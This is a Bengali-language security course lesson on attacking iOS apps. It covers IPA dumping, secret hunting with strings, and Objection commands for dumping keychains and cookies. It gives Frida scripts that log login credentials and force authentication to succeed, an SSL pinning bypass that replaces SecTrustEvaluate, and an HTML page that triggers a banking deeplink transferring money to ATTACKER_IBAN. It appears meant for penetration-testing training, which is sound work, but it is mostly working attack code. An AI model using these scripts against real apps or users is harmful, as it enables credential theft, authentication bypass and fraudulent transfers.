# ক্লাস ০৭: iOS App Hacking — IPA Dump, Objection, Keychain, Frida Hooks 🍎

> **লেভেল:** Advanced | **সময়:** ৫ ঘণ্টা | **পূর্বশর্ত:** ক্লাস ০৬ (Android), Mac preferred

---

## 🎯 এই ক্লাসে যা শিখব

- iOS security architecture
- IPA extraction from device (no AppStore)
- Binary analysis with class-dump & strings
- Frida hooks on iOS
- Objection for iOS runtime analysis
- Keychain data extraction
- SSL pinning bypass on iOS
- URL scheme abuse
- NSUserDefaults & Plist analysis
- Jailbreak detection bypass

---

## 🏗️ iOS Attack Surface

```
iOS App Structure (IPA = ZIP):
┌────────────────────────────────────────────────────┐
│ Payload/App.app/                                    │
│   App (Mach-O binary)      → main executable       │  ← reverse engineer!
│   Info.plist               → app config            │  ← URL schemes, keys
│   *.nib/*.storyboard       → UI layout             │
│   Resources/               → assets, certs         │  ← hardcoded certs!
└────────────────────────────────────────────────────┘

iOS Data Storage:
• NSUserDefaults              → plist in Library/Preferences
• SQLite databases            → Documents/, Library/
• Keychain                    → encrypted system storage
• Core Data                   → Documents/
• Cookies                     → Library/Cookies

Attack Vectors:
• Hardcoded credentials in binary
• Unencrypted sensitive data in plist / SQLite
• SSL pinning bypass → Burp traffic interception
• URL scheme abuse → deeplinking attacks
• Jailbreak bypass → access protected data
```

---

## 🔧 Environment Setup

```bash
# ══════════════════════════════════════
# TOOLS
# ══════════════════════════════════════
# Need: Jailbroken iOS device (or simulator for some tests)
# Jailbreak: Palera1n (A9-A17, iOS 15-17) or Checkra1n (iOS 14)

# Frida on iOS:
# Via Cydia/Sileo: install frida package
# Then locally:
pip3 install frida-tools objection

# class-dump (extract ObjC class headers):
# https://github.com/nygard/class-dump

# ipa-dump (extract IPA from device without AppStore):
# On device: frida-ios-dump
pip3 install frida-ios-dump

# iphonedisk (mount iOS filesystem on Mac):
# brew install libimobiledevice

# idb (iOS debugger - alternative to objection):
pip3 install idb-companion

# SSH into jailbroken device:
ssh root@DEVICE_IP  # default password: alpine!

# ══════════════════════════════════════
# EXTRACT IPA FROM JAILBROKEN DEVICE
# ══════════════════════════════════════
# Method 1: frida-ios-dump
python3 dump.py com.example.app

# Method 2: SSH + manual:
ssh root@DEVICE_IP
find /var/containers/Bundle/Application/ -name "*.app" 2>/dev/null
# Copy the app bundle back
scp -r root@DEVICE_IP:/var/containers/Bundle/Application/UUID/App.app .

# Method 3: ipainstaller from Cydia
ssh root@DEVICE_IP "ipainstaller -l"  # list apps
ssh root@DEVICE_IP "ipainstaller -b com.example.app" -o > app.ipa
```

---

## 📦 Binary Analysis

```bash
# ══════════════════════════════════════
# EXTRACT & ANALYZE IPA
# ══════════════════════════════════════
# IPA is ZIP:
cp App.ipa App.zip && unzip App.zip -d App_extracted

# Binary is at: Payload/App.app/App

# ══════════════════════════════════════
# STRINGS ANALYSIS
# ══════════════════════════════════════
# Extract readable strings from binary:
strings Payload/App.app/App | grep -i "key\|secret\|password\|api\|token\|http"
strings Payload/App.app/App | grep -Eo "https?://[a-zA-Z0-9./_?=%-]+"

# Find hardcoded credentials:
strings Payload/App.app/App | grep -i "bearer\|basic\|sk-\|pk_\|AKIA"

# ══════════════════════════════════════
# CLASS-DUMP (Objective-C headers)
# ══════════════════════════════════════
class-dump -H App.app/App -o headers/
# → Creates .h files for all ObjC classes
ls headers/
cat headers/LoginViewController.h
# Shows: methods, properties, instance variables!

# For Swift: use otool or Ghidra (symbols may be stripped)
otool -l Payload/App.app/App | grep -A3 "LC_SYMTAB"

# ══════════════════════════════════════
# INFO.PLIST ANALYSIS
# ══════════════════════════════════════
# Convert binary plist to XML:
plutil -convert xml1 Payload/App.app/Info.plist -o Info.xml
cat Info.xml

# Key things:
# CFBundleURLSchemes → URL schemes (deeplinks!)
# NSAppTransportSecurity → if HTTPs required
# NSFaceIDUsageDescription → biometric usage
# Any API keys or endpoints

# ══════════════════════════════════════
# DATA STORAGE ANALYSIS (on device)
# ══════════════════════════════════════
# SSH into jailbroken device:
ssh root@DEVICE_IP

# App data location:
BUNDLE_ID="com.example.app"
# Find app UUID:
find /var/containers/Data/Application -maxdepth 1 -type d

# NSUserDefaults (plist):
cat /var/mobile/Containers/Data/Application/UUID/Library/Preferences/com.example.app.plist

# SQLite databases:
find /var/mobile/Containers/Data/Application/UUID/ -name "*.sqlite" -o -name "*.db"
sqlite3 /path/to/database.sqlite ".tables"
sqlite3 /path/to/database.sqlite "SELECT * FROM users LIMIT 10;"

# Cookies:
cat /var/mobile/Containers/Data/Application/UUID/Library/Cookies/Cookies.binarycookies
# Use binarycookiereader.py to parse
```

---

## 🔬 Frida & Objection on iOS

```bash
# ══════════════════════════════════════
# CONNECT FRIDA TO iOS
# ══════════════════════════════════════
# frida-server running on device (via Cydia package)
# USB connection:
frida-ps -U              # list processes
frida-ps -Ua             # list apps
# → Find: com.example.app (PID: 1234)

# ══════════════════════════════════════
# OBJECTION FOR iOS
# ══════════════════════════════════════
# Connect:
objection -g com.example.app explore

# Useful commands:
ios sslpinning disable                  # bypass SSL pinning!
ios keychain dump                       # dump all keychain entries!
ios plist cat /path/to/file.plist      # read plist
ios pasteboard monitor                  # monitor clipboard
ios cookies get                         # get all cookies
ios nsuserdefaults get                  # get NSUserDefaults
ios hooking list classes                # all classes
ios hooking list class_methods CLASS   # methods of a class
ios hooking watch method -[LoginVC authenticate:]  # watch calls

# ══════════════════════════════════════
# KEYCHAIN EXTRACTION (HIGH VALUE!)
# ══════════════════════════════════════
# Keychain stores: passwords, tokens, certificates, private keys!

# Via objection:
ios keychain dump
# → Dumps all keychain items for app!

# Via Frida script:
cat > keychain_dump.js << 'JS'
// Dump iOS Keychain
var SecItemCopyMatching = new NativeFunction(
    Module.findExportByName("Security", "SecItemCopyMatching"),
    "int", ["pointer", "pointer"]
);

var kSecClass = ObjC.classes.NSString.stringWithString_("class");
var dict = {
    "class": "genp",  // kSecClassGenericPassword
    "sync": false,
    "r_Attributes": true
};

var query = ObjC.classes.NSMutableDictionary.new();
query.setObject_forKey_(ObjC.classes.NSString.stringWithString_("genp"), "class");
// ... complex but objection handles this automatically
JS

# ══════════════════════════════════════
# FRIDA HOOKS - iOS SPECIFIC
# ══════════════════════════════════════
# Hook ObjC method:
cat > hook_ios.js << 'JS'
ObjC.schedule(ObjC.mainQueue, function() {
    // Hook login method:
    var LoginVC = ObjC.classes.LoginViewController;

    Interceptor.attach(
        LoginVC["- authenticateWithUsername:password:"].implementation,
        {
            onEnter: function(args) {
                // args[0] = self, args[1] = selector
                // args[2] = username, args[3] = password
                var username = ObjC.Object(args[2]).toString();
                var password = ObjC.Object(args[3]).toString();
                console.log("[*] Login: " + username + " / " + password);
            },
            onLeave: function(retval) {
                console.log("[*] Return value: " + retval);
                retval.replace(1);  // force TRUE → bypass auth!
            }
        }
    );
});
JS

frida -U com.example.app -l hook_ios.js
```

---

## 🔒 SSL Pinning Bypass (iOS)

```bash
# ══════════════════════════════════════
# METHOD 1: OBJECTION (easiest)
# ══════════════════════════════════════
objection -g com.example.app explore
# Inside objection:
ios sslpinning disable
# → All HTTPS traffic now goes through Burp!

# ══════════════════════════════════════
# METHOD 2: SSL KILL SWITCH 2 (Cydia)
# ══════════════════════════════════════
# Install from Cydia: "SSL Kill Switch 2"
# Toggle in Settings → SSL Kill Switch → Enable
# → System-wide SSL pinning disabled!

# ══════════════════════════════════════
# METHOD 3: FRIDA SCRIPT (iOS)
# ══════════════════════════════════════
cat > ios_ssl_bypass.js << 'JS'
// Disable SSL validation in NSURLSession
var NSURLSession = ObjC.classes.NSURLSession;

// Hook URLSession delegate
Interceptor.attach(
    ObjC.classes.NSURLSession.methodsWithScope_(null)
        .filter(m => m.name.indexOf("didReceiveChallenge") !== -1)[0],
    {
        onEnter: function(args) {
            console.log("[*] SSL Challenge intercepted → bypassing...");
        }
    }
);

// Hook SecTrustEvaluate (lower level):
var libSecurity = Process.findModuleByName("Security");
var SecTrustEvaluate = libSecurity.findExportByName("SecTrustEvaluate");

Interceptor.replace(SecTrustEvaluate, new NativeCallback(function(trust, result) {
    console.log("[*] SecTrustEvaluate → forcing success!");
    Memory.writeU32(result, 1);
    return 0;  // errSecSuccess
}, "int", ["pointer", "pointer"]));

console.log("[*] iOS SSL bypass loaded!");
JS

# ══════════════════════════════════════
# BURP SETUP FOR IOS
# ══════════════════════════════════════
# 1. Burp → Proxy → Options → Add: 0.0.0.0:8080
# 2. On iOS: Settings → WiFi → Proxy → Manual
#    Server: Burp_IP, Port: 8080
# 3. Install Burp CA: http://burpsuite/  (on device browser)
#    Settings → General → VPN & Device Management → Install cert
# 4. Trust cert: Settings → General → About → Certificate Trust Settings
```

---

## 🔗 URL Scheme & Deep Link Attacks

```bash
# ══════════════════════════════════════
# FIND URL SCHEMES
# ══════════════════════════════════════
# In Info.plist:
grep -A2 "CFBundleURLSchemes" Info.xml

# Or from strings:
strings App | grep "://"

# Example schemes:
# myapp://login?token=xxx
# myapp://admin/reset
# banking://transfer?to=IBAN&amount=1000

# ══════════════════════════════════════
# TEST URL SCHEME ABUSE
# ══════════════════════════════════════
# On simulator:
xcrun simctl openurl booted "myapp://admin"

# On device via Safari:
# Navigate to: myapp://reset-password?user=admin

# Create malicious web page:
cat > attack.html << 'HTML'
<script>
// Redirect victim to malicious deep link:
window.location = "banking://transfer?to=ATTACKER_IBAN&amount=9999";
</script>
HTML
```

---

## 🎩 Pro Tips

```bash
# Tip 1: Jailbreak is not always needed
# Many iOS vulnerabilities testable on non-jailbroken device:
# → SSL pinning bypass via network-level MitM
# → URL scheme testing via Safari
# → IPA analysis (if you have the IPA file)
# → Some Frida features work without jailbreak!

# Tip 2: Keychain survives app uninstall!
# App stores tokens/passwords in Keychain
# After uninstalling, Keychain items REMAIN
# → Install same app → access OLD tokens!
# Bug: "Keychain data persists after app deletion"
# Severity: Medium → reported on many apps!

# Tip 3: NSLog reveals everything
# Debug builds log to Console
# Connect Mac, open Console → filter by device + app
# Tons of sensitive data logged accidentally!

# Tip 4: Check for arm64e vs arm64 (PAC)
# Modern Apple devices use PAC (Pointer Authentication)
# Makes exploitation harder
# But most bugs still exploitable with proper gadgets

# Tip 5: Backup apps with iTunes/Finder (no jailbreak!)
# iPhone Backup Extractor or iPhone Backup Analyzer
# Extracts: plist files, databases, some app data
# Good starting point without jailbreak!
```

---

## ✅ চেকলিস্ট

- [ ] IPA file extract করেছি জেলব্রেকড device থেকে
- [ ] strings দিয়ে binary থেকে hardcoded secrets খুঁজেছি
- [ ] class-dump দিয়ে ObjC headers extract করেছি
- [ ] objection দিয়ে iOS SSL pinning bypass করেছি
- [ ] Keychain dump করেছি objection দিয়ে
- [ ] Burp Suite দিয়ে iOS app-এর HTTPS traffic intercept করেছি
- [ ] URL scheme abuse করে unauthorized screen access করেছি
- [ ] NSUserDefaults থেকে sensitive data পেয়েছি
- [ ] Frida hook দিয়ে authentication bypass করেছি
